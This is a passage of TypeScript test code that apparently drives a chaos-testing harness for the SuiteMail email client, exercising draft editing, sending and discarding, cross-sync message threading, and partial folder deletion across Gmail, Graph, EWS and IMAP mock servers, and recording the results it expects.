async function runWave18DraftLifecycle(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;

  type DraftRefs = {
    editId: string;
    editAttId?: string;
    sendId: string;
    discardId: string;
  };
  const refsByAccount = new Map<string, DraftRefs>();

  // --- Phase 1: Create 3 server-side drafts per mailbox and sync them into SuiteMail ---
  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      const safeId = mb.accountId.replace(/[^a-zA-Z0-9]/g, "");
      const editSubV1 = `W18 Draft v1 [${mb.accountId}]`;
      const editTokV1 = `w18draftv1_${safeId}`;
      const sendSub = `W18 SendDraft [${mb.accountId}]`;
      const sendTok = `w18senddraft_${safeId}`;
      const discardSub = `W18 DiscardDraft [${mb.accountId}]`;
      const discardTok = `w18discard_${safeId}`;
      const attFilename = `w18-draft-spec-${safeId}.txt`;
      const attBytes = Buffer.from(`Wave 18 draft attachment content for ${mb.accountId}`, "utf8");

      await safeAttack("wave18-draft-lifecycle", mb.accountId, "phase1-create-drafts", async () => {
        if (mb.providerKind === "gmail") {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const createGmailDraft = async (raw: Buffer): Promise<string> => {
            const res = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/drafts`, {
              method: "POST",
              headers: auth,
              body: JSON.stringify({ message: { raw: toBase64Url(raw) } }),
            });
            if (!res.ok) throw new Error(`Gmail POST /drafts failed: HTTP ${res.status}`);
            const data = (await res.json()) as { id: string };
            return data.id;
          };

          const editId = await createGmailDraft(
            buildMimeMessage({
              from: mb.email,
              to: [`recipient-${safeId}@external.test`],
              subject: editSubV1,
              textBody: `Initial draft body token ${editTokV1}`,
              attachments: [{ filename: attFilename, contentType: "text/plain", content: attBytes }],
            }),
          );
          const sendId = await createGmailDraft(
            buildMimeMessage({
              from: mb.email,
              to: [`recipient-${safeId}@external.test`],
              subject: sendSub,
              textBody: `Draft to be sent token ${sendTok}`,
            }),
          );
          const discardId = await createGmailDraft(
            buildMimeMessage({
              from: mb.email,
              to: [`recipient-${safeId}@external.test`],
              subject: discardSub,
              textBody: `Draft to be discarded token ${discardTok}`,
            }),
          );
          refsByAccount.set(mb.accountId, { editId, sendId, discardId });
          return `created=3-gmail-drafts`;
        } else if (mb.providerKind === "msgraph") {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const createGraphDraft = async (payload: Record<string, unknown>): Promise<string> => {
            const res = await fetch(`${ep.graphUrl}/v1.0/me/messages`, {
              method: "POST",
              headers: auth,
              body: JSON.stringify(payload),
            });
            if (!res.ok) throw new Error(`Graph POST /me/messages draft failed: HTTP ${res.status}`);
            const data = (await res.json()) as { id: string };
            return data.id;
          };

          const editId = await createGraphDraft({
            subject: editSubV1,
            body: { contentType: "Text", content: `Initial draft body token ${editTokV1}` },
            toRecipients: [{ emailAddress: { address: `recipient-${safeId}@external.test` } }],
            attachments: [
              {
                "@odata.type": "#microsoft.graph.fileAttachment",
                name: attFilename,
                contentType: "text/plain",
                contentBytes: attBytes.toString("base64"),
              },
            ],
          });
          // Fetch the attachment ID so Phase 2 can delete it over the real Graph REST API
          const attRes = await fetch(
            `${ep.graphUrl}/v1.0/me/messages/${encodeURIComponent(editId)}/attachments`,
            { headers: auth },
          );
          const attData = (await attRes.json()) as { value?: Array<{ id: string }> };
          const editAttId = attData.value?.[0]?.id;

          const sendId = await createGraphDraft({
            subject: sendSub,
            body: { contentType: "Text", content: `Draft to be sent token ${sendTok}` },
            toRecipients: [{ emailAddress: { address: `recipient-${safeId}@external.test` } }],
          });
          const discardId = await createGraphDraft({
            subject: discardSub,
            body: { contentType: "Text", content: `Draft to be discarded token ${discardTok}` },
            toRecipients: [{ emailAddress: { address: `recipient-${safeId}@external.test` } }],
          });
          refsByAccount.set(mb.accountId, { editId, editAttId, sendId, discardId });
          return `created=3-graph-drafts(att=${editAttId ?? "none"})`;
        } else if (mb.providerKind === "ews") {
          const soap = async (body: string) =>
            fetch(ep.ewsUrl, {
              method: "POST",
              headers: {
                "Content-Type": "text/xml; charset=utf-8",
                Authorization: `Bearer ${mb.secret}`,
                "X-AnchorMailbox": mb.email,
              },
              body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"><soap:Body>${body}</soap:Body></soap:Envelope>`,
            });
          const createEwsDraft = async (subject: string, bodyText: string): Promise<string> => {
            const res = await soap(
              `<m:CreateItem MessageDisposition="SaveOnly"><m:SavedItemFolderId><t:DistinguishedFolderId Id="drafts"/></m:SavedItemFolderId><m:Items><t:Message><t:Subject>${subject}</t:Subject><t:Body BodyType="Text">${bodyText}</t:Body><t:ToRecipients><t:Mailbox><t:EmailAddress>recipient-${safeId}@external.test</t:EmailAddress></t:Mailbox></t:ToRecipients></t:Message></m:Items></m:CreateItem>`,
            );
            const xml = await res.text();
            if (!res.ok) throw new Error(`EWS CreateItem draft failed: HTTP ${res.status}`);
            const m = xml.match(/<t:ItemId Id="([^"]+)"/);
            if (!m?.[1]) throw new Error(`EWS CreateItem draft returned no ItemId: ${xml.slice(0, 200)}`);
            return m[1];
          };
          const editId = await createEwsDraft(editSubV1, `Initial draft body token ${editTokV1}`);
          const sendId = await createEwsDraft(sendSub, `Draft to be sent token ${sendTok}`);
          const discardId = await createEwsDraft(discardSub, `Draft to be discarded token ${discardTok}`);
          refsByAccount.set(mb.accountId, { editId, sendId, discardId });
          return `created=3-ews-drafts`;
        } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
          const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
          const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;

          const editUid = await imapAppend(
            host,
            port,
            mb.email,
            mb.secret,
            "Drafts",
            ["\\Draft", "\\Seen"],
            buildMimeMessage({
              from: mb.email,
              to: [`recipient-${safeId}@external.test`],
              subject: editSubV1,
              textBody: `Initial draft body token ${editTokV1}`,
              attachments: [{ filename: attFilename, contentType: "text/plain", content: attBytes }],
            }),
          );
          const sendUid = await imapAppend(
            host,
            port,
            mb.email,
            mb.secret,
            "Drafts",
            ["\\Draft", "\\Seen"],
            buildMimeMessage({
              from: mb.email,
              to: [`recipient-${safeId}@external.test`],
              subject: sendSub,
              textBody: `Draft to be sent token ${sendTok}`,
            }),
          );
          const discardUid = await imapAppend(
            host,
            port,
            mb.email,
            mb.secret,
            "Drafts",
            ["\\Draft", "\\Seen"],
            buildMimeMessage({
              from: mb.email,
              to: [`recipient-${safeId}@external.test`],
              subject: discardSub,
              textBody: `Draft to be discarded token ${discardTok}`,
            }),
          );
          refsByAccount.set(mb.accountId, {
            editId: String(editUid),
            sendId: String(sendUid),
            discardId: String(discardUid),
          });
          return `created=3-imap-drafts(uids=${editUid},${sendUid},${discardUid})`;
        }
        return "skipped";
      });
    }),
  );

  // Sync barrier: ensure SuiteMail downloads and caches all Phase 1 drafts (including attachments & 15s Gmail delta window) before Phase 2!
  await adminFault(ep.adminUrl, "/fault/trigger-sync", {});
  await new Promise((r) => setTimeout(r, 8000));
  await adminFault(ep.adminUrl, "/fault/trigger-sync", {});
  await new Promise((r) => setTimeout(r, 8000));

  // --- Phase 2: Edit draft (+ remove attachment), Send draft (DRAFT->SENT), Discard draft (purge) ---
  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      const refs = refsByAccount.get(mb.accountId);
      if (!refs) return;
      const safeId = mb.accountId.replace(/[^a-zA-Z0-9]/g, "");
      const editSubV1 = `W18 Draft v1 [${mb.accountId}]`;
      const editSubV2 = `W18 Draft v2 [${mb.accountId}]`;
      const editTokV1 = `w18draftv1_${safeId}`;
      const editTokV2 = `w18draftv2_${safeId}`;
      const sendSub = `W18 SendDraft [${mb.accountId}]`;
      const sendTok = `w18senddraft_${safeId}`;
      const discardSub = `W18 DiscardDraft [${mb.accountId}]`;
      const discardTok = `w18discard_${safeId}`;
      const attFilename = `w18-draft-spec-${safeId}.txt`;

      await safeAttack("wave18-draft-lifecycle", mb.accountId, "phase2-mutate-drafts", async () => {
        if (mb.providerKind === "gmail") {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          // A: Edit draft (new subject, new body, attachment removed)
          const v2Raw = buildMimeMessage({
            from: mb.email,
            to: [`recipient-${safeId}@external.test`],
            subject: editSubV2,
            textBody: `Updated draft body token ${editTokV2}`,
          });
          const putRes = await fetch(
            `${ep.gmailUrl}/gmail/v1/users/me/drafts/${encodeURIComponent(refs.editId)}`,
            {
              method: "PUT",
              headers: auth,
              body: JSON.stringify({ message: { raw: toBase64Url(v2Raw) } }),
            },
          );
          if (!putRes.ok) throw new Error(`Gmail PUT /drafts failed: HTTP ${putRes.status}`);

          // B: Send draft (DRAFT -> SENT)
          const sendRes = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/drafts/send`, {
            method: "POST",
            headers: auth,
            body: JSON.stringify({ id: refs.sendId }),
          });
          if (!sendRes.ok) throw new Error(`Gmail POST /drafts/send failed: HTTP ${sendRes.status}`);

          // C: Discard draft
          const delRes = await fetch(
            `${ep.gmailUrl}/gmail/v1/users/me/drafts/${encodeURIComponent(refs.discardId)}`,
            { method: "DELETE", headers: auth },
          );
          if (!delRes.ok) throw new Error(`Gmail DELETE /drafts failed: HTTP ${delRes.status}`);
          return "mutated=edit+send+discard";
        } else if (mb.providerKind === "msgraph") {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          // A: Remove attachment + PATCH subject & body in-place
          if (refs.editAttId) {
            const delAtt = await fetch(
              `${ep.graphUrl}/v1.0/me/messages/${encodeURIComponent(refs.editId)}/attachments/${encodeURIComponent(refs.editAttId)}`,
              { method: "DELETE", headers: auth },
            );
            if (!delAtt.ok) throw new Error(`Graph DELETE attachment failed: HTTP ${delAtt.status}`);
          }
          const patchRes = await fetch(
            `${ep.graphUrl}/v1.0/me/messages/${encodeURIComponent(refs.editId)}`,
            {
              method: "PATCH",
              headers: auth,
              body: JSON.stringify({
                subject: editSubV2,
                body: { contentType: "Text", content: `Updated draft body token ${editTokV2}` },
              }),
            },
          );
          if (!patchRes.ok) throw new Error(`Graph PATCH draft failed: HTTP ${patchRes.status}`);

          // B: Send draft (DRAFT -> SENT)
          const sendRes = await fetch(
            `${ep.graphUrl}/v1.0/me/messages/${encodeURIComponent(refs.sendId)}/send`,
            { method: "POST", headers: auth },
          );
          if (!sendRes.ok) throw new Error(`Graph POST /send failed: HTTP ${sendRes.status}`);

          // C: Discard draft
          const delRes = await fetch(
            `${ep.graphUrl}/v1.0/me/messages/${encodeURIComponent(refs.discardId)}`,
            { method: "DELETE", headers: auth },
          );
          if (!delRes.ok) throw new Error(`Graph DELETE draft failed: HTTP ${delRes.status}`);
          return "mutated=edit(-att)+send+discard";
        } else if (mb.providerKind === "ews") {
          const soap = async (body: string) =>
            fetch(ep.ewsUrl, {
              method: "POST",
              headers: {
                "Content-Type": "text/xml; charset=utf-8",
                Authorization: `Bearer ${mb.secret}`,
                "X-AnchorMailbox": mb.email,
              },
              body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"><soap:Body>${body}</soap:Body></soap:Envelope>`,
            });
          // A: UpdateItem subject & body
          const updRes = await soap(
            `<m:UpdateItem ConflictResolution="AlwaysOverwrite" MessageDisposition="SaveOnly"><m:ItemChanges><t:ItemChange><t:ItemId Id="${refs.editId}"/><t:Updates><t:SetItemField><t:FieldURI FieldURI="item:Subject"/><t:Message><t:Subject>${editSubV2}</t:Subject></t:Message></t:SetItemField><t:SetItemField><t:FieldURI FieldURI="item:Body"/><t:Message><t:Body BodyType="Text">Updated draft body token ${editTokV2}</t:Body></t:Message></t:SetItemField></t:Updates></t:ItemChange></m:ItemChanges></m:UpdateItem>`,
          );
          if (!updRes.ok) throw new Error(`EWS UpdateItem draft failed: HTTP ${updRes.status}`);

          // B: SendItem (DRAFT -> SENT)
          const sendRes = await soap(
            `<m:SendItem SaveItemToFolder="true"><m:ItemIds><t:ItemId Id="${refs.sendId}"/></m:ItemIds><m:SavedItemFolderId><t:DistinguishedFolderId Id="sentitems"/></m:SavedItemFolderId></m:SendItem>`,
          );
          if (!sendRes.ok) throw new Error(`EWS SendItem draft failed: HTTP ${sendRes.status}`);

          // C: DeleteItem (HardDelete)
          const delRes = await soap(
            `<m:DeleteItem DeleteType="HardDelete"><m:ItemIds><t:ItemId Id="${refs.discardId}"/></m:ItemIds></m:DeleteItem>`,
          );
          if (!delRes.ok) throw new Error(`EWS DeleteItem draft failed: HTTP ${delRes.status}`);
          return "mutated=edit+send+discard";
        } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
          const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
          const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;

          // A: Append v2 draft (no attachment) to Drafts, then expunge v1 draft UID
          await imapAppend(
            host,
            port,
            mb.email,
            mb.secret,
            "Drafts",
            ["\\Draft", "\\Seen"],
            buildMimeMessage({
              from: mb.email,
              to: [`recipient-${safeId}@external.test`],
              subject: editSubV2,
              textBody: `Updated draft body token ${editTokV2}`,
            }),
          );
          // B: Append sent copy to Sent, then expunge draft UID from Drafts
          await imapAppend(
            host,
            port,
            mb.email,
            mb.secret,
            "Sent",
            ["\\Seen"],
            buildMimeMessage({
              from: mb.email,
              to: [`recipient-${safeId}@external.test`],
              subject: sendSub,
              textBody: `Draft to be sent token ${sendTok}`,
            }),
          );
          // Expunge old v1 edit draft, old send draft, and discarded draft from Drafts
          const expungeRes = await runImapScript(host, port, mb.email, mb.secret, [
            `SELECT "Drafts"`,
            `UID STORE ${refs.editId},${refs.sendId},${refs.discardId} +FLAGS.SILENT (\\Deleted)`,
            `EXPUNGE`,
          ]);
          if (!(expungeRes[3] ?? "").includes(" OK ")) {
            throw new Error(`IMAP Drafts EXPUNGE failed: ${(expungeRes[3] ?? "").trim()}`);
          }
          // On Proton Bridge, APPEND mirrors Drafts into "All Mail"; expunge those superseded copies too
          if (mb.providerKind === "proton") {
            for (const sub of [editSubV1, discardSub]) {
              const srch = await runImapScript(host, port, mb.email, mb.secret, [
                `SELECT "All Mail"`,
                `UID SEARCH SUBJECT "${sub}"`,
              ]);
              const m = (srch[2] ?? "").match(/\* SEARCH\s+([0-9 ]+)/);
              const uids = m?.[1]?.trim().split(/\s+/).filter(Boolean) ?? [];
              if (uids.length > 0) {
                await runImapScript(host, port, mb.email, mb.secret, [
                  `SELECT "All Mail"`,
                  `UID STORE ${uids.join(",")} +FLAGS.SILENT (\\Deleted)`,
                  `EXPUNGE`,
                ]);
              }
            }
          }
          return "mutated=edit(-att)+send+discard";
        }
        return "skipped";
      });

      // Record oracle expectations for all 3 draft lifecycle scenarios
      await adminFault(ep.adminUrl, "/fault/record-draft-lifecycle-expectation", {
        accountId: mb.accountId,
        scenario: "edit",
        oldSubject: editSubV1,
        expectedSubject: editSubV2,
        oldBodyToken: editTokV1,
        expectedBodyToken: editTokV2,
        expectPresent: true,
        expectedFolderLabel: "DRAFT",
        forbiddenFolderLabels: ["SENT", "INBOX"],
        expectHasAttachments: mb.providerKind !== "ews" ? false : undefined,
        removedAttachmentFilename: mb.providerKind !== "ews" ? attFilename : undefined,
      });
      await adminFault(ep.adminUrl, "/fault/record-draft-lifecycle-expectation", {
        accountId: mb.accountId,
        scenario: "send",
        oldSubject: sendSub,
        expectedSubject: sendSub,
        oldBodyToken: sendTok,
        expectedBodyToken: sendTok,
        expectPresent: true,
        expectedFolderLabel: "SENT",
        forbiddenFolderLabels: ["DRAFT"],
      });
      await adminFault(ep.adminUrl, "/fault/record-draft-lifecycle-expectation", {
        accountId: mb.accountId,
        scenario: "discard",
        oldSubject: discardSub,
        oldBodyToken: discardTok,
        expectPresent: false,
      });
    }),
  );
}

/**
 * Wave 19: Cross-Delta Threading Continuity & Out-of-Order Late Root Arrival.
 *
 * Tests 3 real-world multi-delta threading scenarios:
 *   A (IMAP/Proton) "shallow-reply":
 *     Phase 1 delivers root + reply1 (In-Reply-To: root, References: [root]) and syncs.
 *     Phase 2 (next delta sync) delivers reply2 with ONLY In-Reply-To: reply1 (no References,
 *     valid RFC 5322 behavior of Outlook / Apple Mail mobile / ticketing systems).
 *     All 3 messages MUST belong to 1 thread (no duplicate split thread).
 *   B (IMAP/Proton) "late-bridge":
 *     Phase 1 delivers reply2 (In-Reply-To: reply1, no References) FIRST and syncs.
 *     Phase 2 delivers root + reply1 (In-Reply-To: root, References: [root]).
 *     All 3 messages MUST converge into 1 thread (reply2 must not stay stranded).
 *   C (All providers: Gmail, IMAP, Proton, EWS, Graph) "late-root":
 *     Phase 1 delivers newer reply (T2 = now-5m) FIRST and syncs.
 *     Phase 2 delivers older root (T1 = now-60m) in the same thread/conversation.
 *     Both MUST share 1 thread with message_count=2, threads.snippet & last_message_at
 *     reflecting the newer reply (not regressed to the older root).
 */
async function runWave19CrossDeltaThreadingAndLateRoot(manifest: ChaosManifest): Promise<void> {
  console.log("[chaos-attacker] === Wave 19: Cross-Delta Threading Continuity & Out-of-Order Late Root ===");
  const ep = manifest.endpoints;
  const tag = `W19_${Date.now().toString(36)}`;

  // Track Gmail threadId / EWS & Graph conversationId from Phase 1 for Scenario C
  const lateRootThreadIds = new Map<string, string>();

  // Phase 1: Deliver initial messages before sync
  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      const safeId = mb.accountId.replace(/[^a-zA-Z0-9_-]/g, "");
      await safeAttack("wave19-cross-delta-thread", mb.accountId, "phase1-deliver", async () => {
        const lrConvId = `CONV_W19_LR_${tag}_${safeId}`;
        const lrRootMsgId = `<w19-lr-root-${safeId}-${tag}@chaos.test>`;
        const lrReplyMsgId = `<w19-lr-reply-${safeId}-${tag}@chaos.test>`;
        const lrReplySub = `Re: Wave19 LateRoot ${tag} ${safeId}`;
        const lrReplyTok = `W19LR_NEW_${safeId}_${tag}`;

        // Scenario C (all providers): deliver NEWER reply first
        const resC = await fetch(`${ep.adminUrl}/fault/deliver-cross-delta-msg`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            providerKind: mb.providerKind,
            email: mb.email,
            from: "Bob Reply <bob@w19.test>",
            subject: lrReplySub,
            textBody: `Newer reply arrived first ${lrReplyTok}`,
            dateOffsetSec: -300,
            messageId: lrReplyMsgId,
            inReplyTo: lrRootMsgId,
            references: [lrRootMsgId],
            conversationId: lrConvId,
          }),
        });
        const dataC = (await resC.json()) as { ok: boolean; threadId?: string };
        if (dataC.threadId) {
          lateRootThreadIds.set(mb.accountId, dataC.threadId);
        } else {
          lateRootThreadIds.set(mb.accountId, lrConvId);
        }

        if (mb.providerKind === "imap" || mb.providerKind === "proton") {
          // Scenario A: deliver root + reply1
          const chainRootId = `<w19-chain-root-${safeId}-${tag}@chaos.test>`;
          const chainR1Id = `<w19-chain-r1-${safeId}-${tag}@chaos.test>`;
          await adminFault(ep.adminUrl, "/fault/deliver-cross-delta-msg", {
            providerKind: mb.providerKind,
            email: mb.email,
            from: "Alice Root <alice@w19.test>",
            subject: `Wave19 Chain ${tag} ${safeId} [root]`,
            textBody: `Chain root body ${tag}`,
            dateOffsetSec: -1800,
            messageId: chainRootId,
          });
          await adminFault(ep.adminUrl, "/fault/deliver-cross-delta-msg", {
            providerKind: mb.providerKind,
            email: mb.email,
            from: "Bob Mid <bob@w19.test>",
            subject: `Re: Wave19 Chain ${tag} ${safeId} [r1]`,
            textBody: `Chain reply1 body ${tag}`,
            dateOffsetSec: -1200,
            messageId: chainR1Id,
            inReplyTo: chainRootId,
            references: [chainRootId],
          });

          // Scenario B: deliver reply2 FIRST (referencing not-yet-arrived reply1, no References)
          const bridgeR1Id = `<w19-bridge-r1-${safeId}-${tag}@chaos.test>`;
          const bridgeR2Id = `<w19-bridge-r2-${safeId}-${tag}@chaos.test>`;
          await adminFault(ep.adminUrl, "/fault/deliver-cross-delta-msg", {
            providerKind: mb.providerKind,
            email: mb.email,
            from: "Carol Leaf <carol@w19.test>",
            subject: `Re: Wave19 Bridge ${tag} ${safeId} [r2]`,
            textBody: `Bridge reply2 newest snippet W19BR_NEW_${safeId}_${tag}`,
            dateOffsetSec: -300,
            messageId: bridgeR2Id,
            inReplyTo: bridgeR1Id,
          });
          return "delivered=late-root(reply)+chain(root,r1)+bridge(r2)";
        }
        return "delivered=late-root(reply)";
      });
    }),
  );

  // Sync Phase 1 messages into SQLite before Phase 2 delta
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3000));
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 2000));

  // Phase 2: Deliver follow-up / late-arriving messages in a separate delta pass
  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      const safeId = mb.accountId.replace(/[^a-zA-Z0-9_-]/g, "");
      const lrRootSub = `Wave19 LateRoot ${tag} ${safeId}`;
      const lrReplySub = `Re: Wave19 LateRoot ${tag} ${safeId}`;
      const lrReplyTok = `W19LR_NEW_${safeId}_${tag}`;

      await safeAttack("wave19-cross-delta-thread", mb.accountId, "phase2-deliver", async () => {
        const lrRootMsgId = `<w19-lr-root-${safeId}-${tag}@chaos.test>`;
        const lrTid = lateRootThreadIds.get(mb.accountId);

        // Scenario C (all providers): deliver OLDER root in the same thread/conversation
        await adminFault(ep.adminUrl, "/fault/deliver-cross-delta-msg", {
          providerKind: mb.providerKind,
          email: mb.email,
          from: "Alice Root <alice@w19.test>",
          subject: lrRootSub,
          textBody: `Older root arrived late W19LR_OLD_${safeId}_${tag}`,
          dateOffsetSec: -3600,
          messageId: lrRootMsgId,
          threadId: mb.providerKind === "gmail" ? lrTid : undefined,
          conversationId: mb.providerKind === "ews" || mb.providerKind === "msgraph" ? lrTid : undefined,
        });

        if (mb.providerKind === "imap" || mb.providerKind === "proton") {
          // Scenario A: deliver reply2 with ONLY In-Reply-To: reply1 (no References header)
          const chainR1Id = `<w19-chain-r1-${safeId}-${tag}@chaos.test>`;
          const chainR2Id = `<w19-chain-r2-${safeId}-${tag}@chaos.test>`;
          await adminFault(ep.adminUrl, "/fault/deliver-cross-delta-msg", {
            providerKind: mb.providerKind,
            email: mb.email,
            from: "Carol Leaf <carol@w19.test>",
            subject: `Re: Wave19 Chain ${tag} ${safeId} [r2]`,
            textBody: `Chain reply2 latest snippet W19CH_NEW_${safeId}_${tag}`,
            dateOffsetSec: -300,
            messageId: chainR2Id,
            inReplyTo: chainR1Id,
          });

          // Scenario B: deliver root + bridging reply1
          const bridgeRootId = `<w19-bridge-root-${safeId}-${tag}@chaos.test>`;
          const bridgeR1Id = `<w19-bridge-r1-${safeId}-${tag}@chaos.test>`;
          await adminFault(ep.adminUrl, "/fault/deliver-cross-delta-msg", {
            providerKind: mb.providerKind,
            email: mb.email,
            from: "Alice Root <alice@w19.test>",
            subject: `Wave19 Bridge ${tag} ${safeId} [root]`,
            textBody: `Bridge root body ${tag}`,
            dateOffsetSec: -1800,
            messageId: bridgeRootId,
          });
          await adminFault(ep.adminUrl, "/fault/deliver-cross-delta-msg", {
            providerKind: mb.providerKind,
            email: mb.email,
            from: "Bob Mid <bob@w19.test>",
            subject: `Re: Wave19 Bridge ${tag} ${safeId} [r1]`,
            textBody: `Bridge reply1 body ${tag}`,
            dateOffsetSec: -1200,
            messageId: bridgeR1Id,
            inReplyTo: bridgeRootId,
            references: [bridgeRootId],
          });
          return "delivered=late-root(root)+chain(r2)+bridge(root,r1)";
        }
        return "delivered=late-root(root)";
      });

      // Record oracle expectations
      await adminFault(ep.adminUrl, "/fault/record-cross-delta-thread-expectation", {
        accountId: mb.accountId,
        scenario: "late-root",
        subjects: [lrRootSub, lrReplySub],
        newestSubject: lrReplySub,
        expectedNewestSnippetToken: lrReplyTok,
        expectedMessageCount: 2,
      });

      if (mb.providerKind === "imap" || mb.providerKind === "proton") {
        await adminFault(ep.adminUrl, "/fault/record-cross-delta-thread-expectation", {
          accountId: mb.accountId,
          scenario: "shallow-reply",
          subjects: [
            `Wave19 Chain ${tag} ${safeId} [root]`,
            `Re: Wave19 Chain ${tag} ${safeId} [r1]`,
            `Re: Wave19 Chain ${tag} ${safeId} [r2]`,
          ],
          newestSubject: `Re: Wave19 Chain ${tag} ${safeId} [r2]`,
          expectedNewestSnippetToken: `W19CH_NEW_${safeId}_${tag}`,
          expectedMessageCount: 3,
        });

        await adminFault(ep.adminUrl, "/fault/record-cross-delta-thread-expectation", {
          accountId: mb.accountId,
          scenario: "late-bridge",
          subjects: [
            `Wave19 Bridge ${tag} ${safeId} [root]`,
            `Re: Wave19 Bridge ${tag} ${safeId} [r1]`,
            `Re: Wave19 Bridge ${tag} ${safeId} [r2]`,
          ],
          newestSubject: `Re: Wave19 Bridge ${tag} ${safeId} [r2]`,
          expectedNewestSnippetToken: `W19BR_NEW_${safeId}_${tag}`,
          expectedMessageCount: 3,
        });
      }
    }),
  );
}

/**
 * Wave 20: Server-side custom folder/label deletion on a multi-message cross-folder thread.
 *
 * Each mailbox was seeded before initial sync with a 2-message conversation:
 *   - Message 1 (older, READ, UNSTARRED, NO attachments) in INBOX (survives).
 *   - Message 2 (newer, UNREAD, STARRED, WITH attachment) in custom folder/label
 *     `DoomedPartial_<accountId>`.
 *
 * Wave 20 deletes `DoomedPartial_<accountId>` over each server's real wire protocol.
 * On folder-based providers (IMAP, Proton, EWS, Graph), deleting the folder deletes Message 2
 * while Message 1 survives in INBOX — SuiteMail MUST prune Message 2 AND recompute the
 * surviving thread row (message_count=1, is_read=1, is_starred=0, has_attachments=0,
 * snippet/last_message_at reverted to Message 1, STARRED/UNREAD/deleted-folder removed from
 * thread_labels). On Gmail, deleting a label is non-destructive so both messages survive
 * while the label is pruned from `labels` and `thread_labels`.
 */
async function runWave20PartialFolderDeleteRecompute(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;

  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      const folderName = `DoomedPartial_${mb.accountId}`;
      const rootSubject = `Wave20 Partial FolderDel Root [${mb.accountId}]`;
      const doomedSubject = `Re: ${rootSubject}`;
      const survivingSnippetToken = `W20_SURV_${mb.accountId}`;
      const deletedSnippetToken = `W20_DOOMED_${mb.accountId}`;

      if (mb.providerKind === "gmail") {
        await safeAttack("wave20-partial-folder-delete", mb.accountId, "gmail-delete-partial-thread-label", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.gmailUrl}/gmail/v1/users/me/labels`, { headers: auth })
          ).json()) as { labels?: Array<{ id: string; name: string }> };
          const target = (listRes.labels ?? []).find((l) => l.name === folderName);
          if (!target) return "not-found";
          const delRes = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/labels/${encodeURIComponent(target.id)}`, {
            method: "DELETE",
            headers: auth,
          });
          if (!delRes.ok) throw new Error(`DELETE label failed: HTTP ${delRes.status}`);
          await adminFault(ep.adminUrl, "/fault/record-partial-folder-delete-expectation", {
            accountId: mb.accountId,
            deletedFolderName: folderName,
            deletedLabelId: target.id,
            survivingSubject: rootSubject,
            deletedSubject: doomedSubject,
            survivingSnippetToken,
            deletedSnippetToken,
            expectDeletedMessagePruned: false,
          });
          return `deletedLabel=${target.id}`;
        });
      } else if (mb.providerKind === "msgraph") {
        await safeAttack("wave20-partial-folder-delete", mb.accountId, "graph-delete-partial-thread-folder", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.graphUrl}/v1.0/me/mailFolders?$top=100`, { headers: auth })
          ).json()) as { value?: Array<{ id: string; displayName: string }> };
          const target = (listRes.value ?? []).find((f) => f.displayName === folderName);
          if (!target) return "not-found";
          const delRes = await fetch(`${ep.graphUrl}/v1.0/me/mailFolders/${encodeURIComponent(target.id)}`, {
            method: "DELETE",
            headers: auth,
          });
          if (!delRes.ok) throw new Error(`DELETE mailFolder failed: HTTP ${delRes.status}`);
          await adminFault(ep.adminUrl, "/fault/record-partial-folder-delete-expectation", {
            accountId: mb.accountId,
            deletedFolderName: folderName,
            deletedLabelId: target.id,
            survivingSubject: rootSubject,
            deletedSubject: doomedSubject,
            survivingSnippetToken,
            deletedSnippetToken,
            expectDeletedMessagePruned: true,
          });
          return `deletedFolder=${target.id}`;
        });
      } else if (mb.providerKind === "ews") {
        await safeAttack("wave20-partial-folder-delete", mb.accountId, "ews-delete-partial-thread-folder", async () => {
          const soap = async (body: string) =>
            fetch(ep.ewsUrl, {
              method: "POST",
              headers: {
                "Content-Type": "text/xml; charset=utf-8",
                Authorization: `Bearer ${mb.secret}`,
                "X-AnchorMailbox": mb.email,
              },
              body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"><soap:Body>${body}</soap:Body></soap:Envelope>`,
            });

          const findXml = await (
            await soap(
              `<m:FindFolder Traversal="Deep"><m:FolderShape><t:BaseShape>Default</t:BaseShape></m:FolderShape><m:ParentFolderIds><t:DistinguishedFolderId Id="msgfolderroot"/></m:ParentFolderIds></m:FindFolder>`,
            )
          ).text();

          let folderId: string | null = null;
          const folderRegex = /<t:Folder>[\s\S]*?<\/t:Folder>/g;
          for (const match of findXml.matchAll(folderRegex)) {
            const block = match[0];
